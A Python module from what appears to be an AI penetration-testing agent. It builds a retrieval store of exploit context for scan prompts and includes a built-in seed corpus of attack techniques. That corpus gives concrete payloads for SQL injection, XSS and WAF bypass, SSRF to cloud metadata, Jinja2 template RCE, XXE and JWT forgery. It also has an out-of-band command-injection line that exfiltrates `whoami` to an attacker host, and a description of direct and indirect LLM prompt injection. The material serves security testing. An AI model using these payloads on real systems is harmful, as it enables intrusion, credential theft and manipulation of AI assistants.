"""RAG engine: historical exploit/CVE/cheatsheet context for scan prompts.

Backed by ChromaDB (an optional dependency — install with
``pip install strix-agent[knowledge]``). Importing this module never touches
the network: the engine ships with a small built-in seed corpus so
``get_context()`` is useful offline immediately. ``refresh_from_network()``
is the explicit, opt-in path that pulls fresh data from NVD/OWASP/Exploit-DB.
"""

from __future__ import annotations

import csv
import hashlib
import io
import json
import logging
import math
import re
from dataclasses import dataclass, field
from pathlib import Path
from typing import TYPE_CHECKING, Any

import requests


if TYPE_CHECKING:
    from collections.abc import Iterable

logger = logging.getLogger(__name__)

_DEFAULT_PERSIST_DIR = Path.home() / ".strix" / "knowledge" / "chroma"
_COLLECTION_NAME = "strix_knowledge"
_REQUEST_TIMEOUT_SECONDS = 15


class KnowledgeUnavailableError(RuntimeError):
    """Raised when RAGEngine is used without the optional ``chromadb`` dependency."""


@dataclass
class KnowledgeSource:
    """One retrievable unit of security knowledge."""

    id: str
    title: str
    text: str
    source: str  # "seed" | "owasp" | "cve" | "exploitdb" | "hackerone"
    tags: list[str] = field(default_factory=list)
    url: str = ""


class HashingEmbeddingFunction:
    """Deterministic, dependency-free bag-of-words embedding.

    Not a semantic embedding model — chosen so RAGEngine works fully offline
    and in tests without downloading an ML model on first use (chromadb's
    default embedding function does exactly that, ~80MB via onnxruntime).
    Retrieval quality is token-overlap only; pass a real ``embedding_function``
    (sentence-transformers, litellm embeddings, ...) to the RAGEngine
    constructor for production-grade semantic search.
    """

    _DIM = 256
    _TOKEN_RE = re.compile(r"[a-z0-9]+")

    @staticmethod
    def name() -> str:
        return "strix-hashing-embedding-v1"

    def is_legacy(self) -> bool:
        return False

    def default_space(self) -> str:
        return "cosine"

    def supported_spaces(self) -> list[str]:
        return ["cosine", "l2", "ip"]

    def get_config(self) -> dict[str, Any]:
        return {"dim": self._DIM}

    @staticmethod
    def build_from_config(_config: dict[str, Any]) -> HashingEmbeddingFunction:
        return HashingEmbeddingFunction()

    def __call__(self, input: list[str]) -> list[list[float]]:  # noqa: A002
        return [self._embed(text) for text in input]

    def embed_query(self, input: list[str]) -> list[list[float]]:  # noqa: A002
        return self(input)

    def _embed(self, text: str) -> list[float]:
        vec = [0.0] * self._DIM
        for tok in self._TOKEN_RE.findall(text.lower()):
            idx = int(hashlib.sha1(tok.encode(), usedforsecurity=False).hexdigest(), 16)
            vec[idx % self._DIM] += 1.0
        norm = math.sqrt(sum(v * v for v in vec)) or 1.0
        return [v / norm for v in vec]


def _chroma_client(persist_dir: Path) -> Any:
    try:
        import chromadb
    except ImportError as exc:
        raise KnowledgeUnavailableError(
            "RAGEngine needs the optional 'chromadb' dependency. "
            "Install with: pip install 'strix-agent[knowledge]'"
        ) from exc
    persist_dir.mkdir(parents=True, exist_ok=True)
    return chromadb.PersistentClient(path=str(persist_dir))


class RAGEngine:
    """Vector-store-backed retrieval of historical exploit context."""

    def __init__(
        self,
        persist_dir: Path | None = None,
        embedding_function: Any = None,
        *,
        auto_seed: bool = True,
    ) -> None:
        self._persist_dir = persist_dir or _DEFAULT_PERSIST_DIR
        self._embedding_function = embedding_function or HashingEmbeddingFunction()
        client = _chroma_client(self._persist_dir)
        self._collection = client.get_or_create_collection(
            name=_COLLECTION_NAME, embedding_function=self._embedding_function
        )
        if auto_seed and self._collection.count() == 0:
            self.ingest(seed_corpus())

    @staticmethod
    def is_available() -> bool:
        try:
            import chromadb  # noqa: F401
        except ImportError:
            return False
        return True

    def ingest(self, sources: Iterable[KnowledgeSource]) -> int:
        """Upsert sources into the collection. Returns the number ingested."""
        batch = list(sources)
        if not batch:
            return 0
        self._collection.upsert(
            ids=[s.id for s in batch],
            documents=[s.text for s in batch],
            metadatas=[
                {"title": s.title, "source": s.source, "tags": ",".join(s.tags), "url": s.url}
                for s in batch
            ],
        )
        return len(batch)

    def get_context(self, tech_stack: list[str], finding_type: str, n_results: int = 5) -> str:
        """Return a prompt-ready text block of the most relevant known exploits.

        Empty string if the collection has nothing indexed yet, or nothing
        matches — callers append this to the system prompt unconditionally.
        """
        count = self._collection.count()
        if count == 0:
            return ""
        query = f"{finding_type} vulnerability exploitation techniques for {', '.join(tech_stack)}"
        results = self._collection.query(query_texts=[query], n_results=min(n_results, count))
        docs = (results.get("documents") or [[]])[0]
        metas = (results.get("metadatas") or [[]])[0]
        if not docs:
            return ""
        blocks = []
        for doc, meta in zip(docs, metas, strict=False):
            title = meta.get("title", "")
            source = str(meta.get("source", "")).upper()
            url = meta.get("url", "")
            header = f"[{source}] {title}" + (f" ({url})" if url else "")
            blocks.append(f"{header}\n{doc}")
        return "\n\n---\n\n".join(blocks)

    def stats(self) -> dict[str, int]:
        return {"documents": self._collection.count()}

    def refresh_from_network(
        self, sources: tuple[str, ...] = ("owasp", "exploitdb", "cve"), cve_keyword: str = "web"
    ) -> dict[str, int]:
        """Explicit, opt-in network refresh. Never called automatically.

        Per-source failures (network down, rate limit, schema change) are
        caught and logged individually so one bad source doesn't block the
        others.
        """
        counts: dict[str, int] = {}
        loaders = {
            "owasp": load_owasp_cheatsheets,
            "exploitdb": load_exploitdb,
            "cve": lambda: load_nvd_cves(cve_keyword),
        }
        for name in sources:
            loader = loaders.get(name)
            if loader is None:
                continue
            try:
                fetched = loader()
            except Exception:
                logger.exception("Knowledge refresh failed for source %r", name)
                counts[name] = 0
                continue
            counts[name] = self.ingest(fetched)
        return counts


def seed_corpus() -> list[KnowledgeSource]:
    """Small, curated, built-in knowledge base — public, well-known exploitation
    patterns. Keeps RAGEngine useful with zero network access / setup."""
    entries = [
        (
            "sqli-union",
            "SQL Injection — UNION-based extraction",
            "UNION SELECT attacks require matching column count "
            "(ORDER BY N to bisect) and compatible types. Use "
            "UNION SELECT NULL,NULL,... incrementally, then substitute string "
            "columns to pinpoint reflection. GROUP_CONCAT/STRING_AGG to "
            "exfiltrate multiple rows in one response. WAFs often block "
            "'UNION SELECT' literally — bypass with inline comments "
            "(UNI/**/ON SEL/**/ECT), case variation, or double URL-encoding.",
            ["sql", "sqli", "database", "mysql", "postgresql"],
        ),
        (
            "sqli-blind-time",
            "SQL Injection — time-based blind",
            "When no error/content-length signal exists, use SLEEP(n) "
            "(MySQL), pg_sleep(n) (Postgres), WAITFOR DELAY (MSSQL) inside a "
            "boolean condition: ' AND IF(1=1,SLEEP(5),0)--. Binary-search "
            "extracted values (SUBSTRING(password,1,1) > 'm') to cut request "
            "count from O(n*95) to O(n*7).",
            ["sql", "sqli", "blind", "timing"],
        ),
        (
            "xss-reflected-bypass",
            "Reflected XSS — filter/WAF bypass techniques",
            "When <script> is stripped, try event handlers on allowed tags "
            "(<img src=x onerror=...>), SVG (<svg onload=...>), or "
            "javascript: URIs in href/src. Case variation (<ScRiPt>), null "
            "bytes, and HTML entity encoding of parts of the payload defeat "
            "naive regex filters. For CSP-protected pages, look for JSONP "
            "endpoints or allow-listed CDN scripts as a gadget.",
            ["xss", "javascript", "csp", "waf-bypass"],
        ),
        (
            "ssrf-cloud-metadata",
            "SSRF — cloud metadata endpoint exfiltration",
            "Internal SSRF against 169.254.169.254 (AWS/GCP/Azure instance "
            "metadata) can leak IAM role credentials "
            "(/latest/meta-data/iam/security-credentials/<role>). Bypass "
            "IP-based blocklists with decimal IP (2852039166), IPv6-mapped "
            "(::ffff:169.254.169.254), DNS rebinding, or redirect chains "
            "through an attacker-controlled host that 302s to the metadata IP.",
            ["ssrf", "aws", "gcp", "azure", "cloud"],
        ),
        (
            "idor-broken-authz",
            "IDOR / Broken Object-Level Authorization",
            "Enumerate sequential/predictable IDs across every "
            "object-returning endpoint, including nested resources "
            "(/users/1/orders/2). Test with a second low-privilege account's "
            "token against the first account's object IDs. GraphQL and "
            "batch/bulk endpoints frequently skip per-object authz that REST "
            "equivalents enforce.",
            ["idor", "authorization", "bola", "api"],
        ),
        (
            "deserialization-java",
            "Insecure Deserialization — Java gadget chains",
            "Look for readObject/ObjectInputStream on user-controlled "
            "input, or libraries (Jackson polymorphic typing, "
            "XMLDecoder). Use ysoserial gadget chains "
            "(CommonsCollections, Spring1, Groovy1) matched to the "
            "libraries on the classpath. Confirm with an out-of-band "
            "DNS/HTTP callback gadget before attempting RCE payloads.",
            ["deserialization", "java", "rce", "ysoserial"],
        ),
        (
            "ssti-detection",
            "Server-Side Template Injection — detection and RCE",
            "Probe with ${7*7}, {{7*7}}, #{7*7}, <%= 7*7 %> to fingerprint "
            "the engine from which one evaluates. Jinja2: "
            "{{config.items()}} then "
            "{{cycler.__init__.__globals__.os.popen('id').read()}}. "
            "Freemarker/Velocity have their own object-graph-walking RCE "
            "gadgets — match payload to the fingerprinted engine, not a "
            "generic list.",
            ["ssti", "template-injection", "jinja2", "rce"],
        ),
        (
            "xxe-oob",
            "XXE — out-of-band data exfiltration",
            "When inline XXE (<!ENTITY xxe SYSTEM 'file:///etc/passwd'>) "
            "isn't reflected, use OOB via an external DTD hosted on an "
            "attacker server: parameter entities chain "
            "file-read -> HTTP request with the file content as a URL "
            "parameter. Blind XXE also enables SSRF against internal "
            "services even without direct exfiltration.",
            ["xxe", "xml", "ssrf", "oob"],
        ),
        (
            "path-traversal-encoding",
            "Path Traversal — encoding bypass techniques",
            "When ../ is stripped once, use ....// (survives naive single-pass "
            "replace), URL-encoded (%2e%2e%2f), double-encoded (%252e%252e%252f), "
            "or absolute paths on Windows (C:\\). Null-byte truncation "
            "(file.php%00.jpg) works on older PHP. Combine with a known base "
            "directory leak (error messages, stack traces) to build a "
            "reliable absolute-path payload.",
            ["path-traversal", "lfi", "encoding"],
        ),
        (
            "jwt-attacks",
            "JWT — algorithm confusion and signature bypass",
            "Try alg:none (strip signature entirely, some libraries accept "
            "it). RS256->HS256 confusion: sign with the server's public key "
            "as an HMAC secret if the verifier doesn't pin the algorithm. "
            "Check 'kid' header for path traversal/SQLi into key lookup, and "
            "brute-force weak HMAC secrets against known JWT wordlists.",
            ["jwt", "authentication", "algorithm-confusion"],
        ),
        (
            "prototype-pollution",
            "Prototype Pollution -> RCE chains (Node.js)",
            'Payloads like {"__proto__":{"polluted":true}} via JSON merge '
            "libraries (lodash.merge pre-4.17.21, deep-extend) pollute "
            "Object.prototype. Escalate to RCE via gadgets in the app's own "
            "code (child_process options object pollution) or "
            "template-engine option pollution (ejs 'outputFunctionName').",
            ["prototype-pollution", "nodejs", "javascript", "rce"],
        ),
        (
            "command-injection-blind",
            "OS Command Injection — blind exfiltration",
            "When output isn't reflected, chain with time-based "
            "($(sleep 5)) or OOB DNS (`nslookup $(whoami).attacker.oob`, "
            "curl). Filter bypass: $IFS instead of spaces, backslash "
            "splitting of blocked keywords (w'h'oami), and "
            "base64-encode-then-decode to smuggle payloads past keyword "
            "denylists.",
            ["command-injection", "rce", "blind", "oob"],
        ),
        (
            "auth-bypass-logic",
            "Authentication Bypass — logic flaws",
            "Check password-reset token entropy/predictability, "
            "response-differential leaks (does the app respond differently "
            "for valid vs invalid usernames?), and 2FA flows that don't "
            "re-validate the first factor after the OTP step "
            "(state-machine bypass by replaying/skipping steps).",
            ["authentication", "logic-flaw", "2fa", "password-reset"],
        ),
        (
            "cors-misconfig",
            "CORS Misconfiguration — credentialed cross-origin reads",
            "Access-Control-Allow-Origin reflecting the Origin header "
            "combined with Access-Control-Allow-Credentials:true lets any "
            "site read authenticated responses. Also check for a "
            "regex-based allow-list that accepts 'evil-example.com.attacker.com' "
            "or 'null' origin (from sandboxed iframes).",
            ["cors", "misconfiguration", "browser"],
        ),
        (
            "graphql-introspection",
            "GraphQL — introspection and batching abuse",
            "If introspection isn't disabled in production, "
            "__schema{types{name,fields{name}}} maps the entire API "
            "including undocumented mutations. Batch multiple queries in "
            "one request to bypass per-request rate limiting, and check "
            "field-level authorization separately from operation-level "
            "authorization — GraphQL resolvers commonly miss the former.",
            ["graphql", "api", "introspection"],
        ),
        (
            "llm-prompt-injection",
            "LLM Prompt Injection — direct and indirect",
            "Direct: instruct the model to ignore prior instructions, "
            "reveal its system prompt, or role-play past safety training. "
            "Indirect: plant instructions in content the model will later "
            "retrieve/read (a web page, document, email) — the model can't "
            "distinguish data from instructions unless the app explicitly "
            "isolates them. Test both against every LLM-integrated feature, "
            "not just the primary chat interface.",
            ["llm", "prompt-injection", "ai", "jailbreak"],
        ),
    ]
    return [
        KnowledgeSource(id=eid, title=title, text=text, source="seed", tags=tags)
        for eid, title, text, tags in entries
    ]


def load_owasp_cheatsheets(limit: int = 30) -> list[KnowledgeSource]:
    """Fetch cheat sheet markdown from the public OWASP CheatSheetSeries repo."""
    api_url = (
        "https://api.github.com/repos/OWASP/CheatSheetSeries/contents/cheatsheets"
    )
    resp = requests.get(api_url, timeout=_REQUEST_TIMEOUT_SECONDS)
    resp.raise_for_status()
    entries = resp.json()

    sources: list[KnowledgeSource] = []
    for entry in entries[:limit]:
        name = entry.get("name", "")
        download_url = entry.get("download_url")
        if not name.endswith(".md") or not download_url:
            continue
        try:
            file_resp = requests.get(download_url, timeout=_REQUEST_TIMEOUT_SECONDS)
            file_resp.raise_for_status()
        except Exception:  # noqa: BLE001
            logger.debug("Failed to fetch OWASP cheatsheet %s", name, exc_info=True)
            continue
        title = name.removesuffix(".md").replace("_", " ")
        sources.append(
            KnowledgeSource(
                id=f"owasp-{name}",
                title=f"OWASP Cheat Sheet: {title}",
                text=file_resp.text[:8000],
                source="owasp",
                tags=["owasp", "cheatsheet"],
                url=(
                    "https://cheatsheetseries.owasp.org/cheatsheets/"
                    f"{name.removesuffix('.md')}.html"
                ),
            )
        )
    return sources


def load_nvd_cves(keyword: str, results_per_page: int = 50) -> list[KnowledgeSource]:
    """Fetch recent CVEs matching a keyword from the public NVD REST API."""
    resp = requests.get(
        "https://services.nvd.nist.gov/rest/json/cves/2.0",
        params={"keywordSearch": keyword, "resultsPerPage": str(results_per_page)},
        timeout=_REQUEST_TIMEOUT_SECONDS,
    )
    resp.raise_for_status()
    data = resp.json()

    sources = []
    for item in data.get("vulnerabilities", []):
        cve = item.get("cve", {})
        cve_id = cve.get("id", "")
        if not cve_id:
            continue
        descriptions = cve.get("descriptions", [])
        text = next((d["value"] for d in descriptions if d.get("lang") == "en"), "")
        if not text:
            continue
        metrics = cve.get("metrics", {})
        severity = ""
        for key in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
            metric_list = metrics.get(key)
            if metric_list:
                severity = metric_list[0].get("cvssData", {}).get("baseSeverity", "")
                break
        sources.append(
            KnowledgeSource(
                id=f"cve-{cve_id}",
                title=f"{cve_id} ({severity or 'unrated'})",
                text=text,
                source="cve",
                tags=["cve", keyword],
                url=f"https://nvd.nist.gov/vuln/detail/{cve_id}",
            )
        )
    return sources


def load_exploitdb(limit: int = 200) -> list[KnowledgeSource]:
    """Fetch the public Exploit-DB CSV index (title/type/platform metadata,
    no exploit code) from its GitLab mirror."""
    resp = requests.get(
        "https://gitlab.com/exploit-database/exploitdb/-/raw/main/files_exploits.csv",
        timeout=_REQUEST_TIMEOUT_SECONDS,
    )
    resp.raise_for_status()
    reader = csv.DictReader(io.StringIO(resp.text))

    sources = []
    for row in reader:
        edb_id = row.get("id", "")
        title = row.get("description", "")
        if not edb_id or not title:
            continue
        platform = row.get("platform", "")
        exploit_type = row.get("type", "")
        sources.append(
            KnowledgeSource(
                id=f"exploitdb-{edb_id}",
                title=title,
                text=f"{title} (platform: {platform}, type: {exploit_type})",
                source="exploitdb",
                tags=[t for t in (platform, exploit_type) if t],
                url=f"https://www.exploit-db.com/exploits/{edb_id}",
            )
        )
        if len(sources) >= limit:
            break
    return sources


def load_hackerone_export(path: Path) -> list[KnowledgeSource]:
    """Load public HackerOne disclosure summaries from a local JSONL export.

    HackerOne's public Hacktivity feed has no stable, unauthenticated bulk
    API — rather than scrape HTML, this loader reads a JSONL file the
    operator exports themselves (one JSON object per line with at least
    ``id``, ``title``, ``summary``/``vulnerability_information`` fields),
    e.g. via HackerOne's own GraphQL API with a personal token.
    """
    sources = []
    with path.open(encoding="utf-8") as f:
        for raw_line in f:
            stripped = raw_line.strip()
            if not stripped:
                continue
            row = json.loads(stripped)
            report_id = row.get("id")
            title = row.get("title", "")
            text = row.get("summary") or row.get("vulnerability_information", "")
            if not report_id or not text:
                continue
            sources.append(
                KnowledgeSource(
                    id=f"hackerone-{report_id}",
                    title=title or f"HackerOne report {report_id}",
                    text=text[:8000],
                    source="hackerone",
                    tags=["hackerone", "disclosure"],
                    url=f"https://hackerone.com/reports/{report_id}",
                )
            )
    return sources
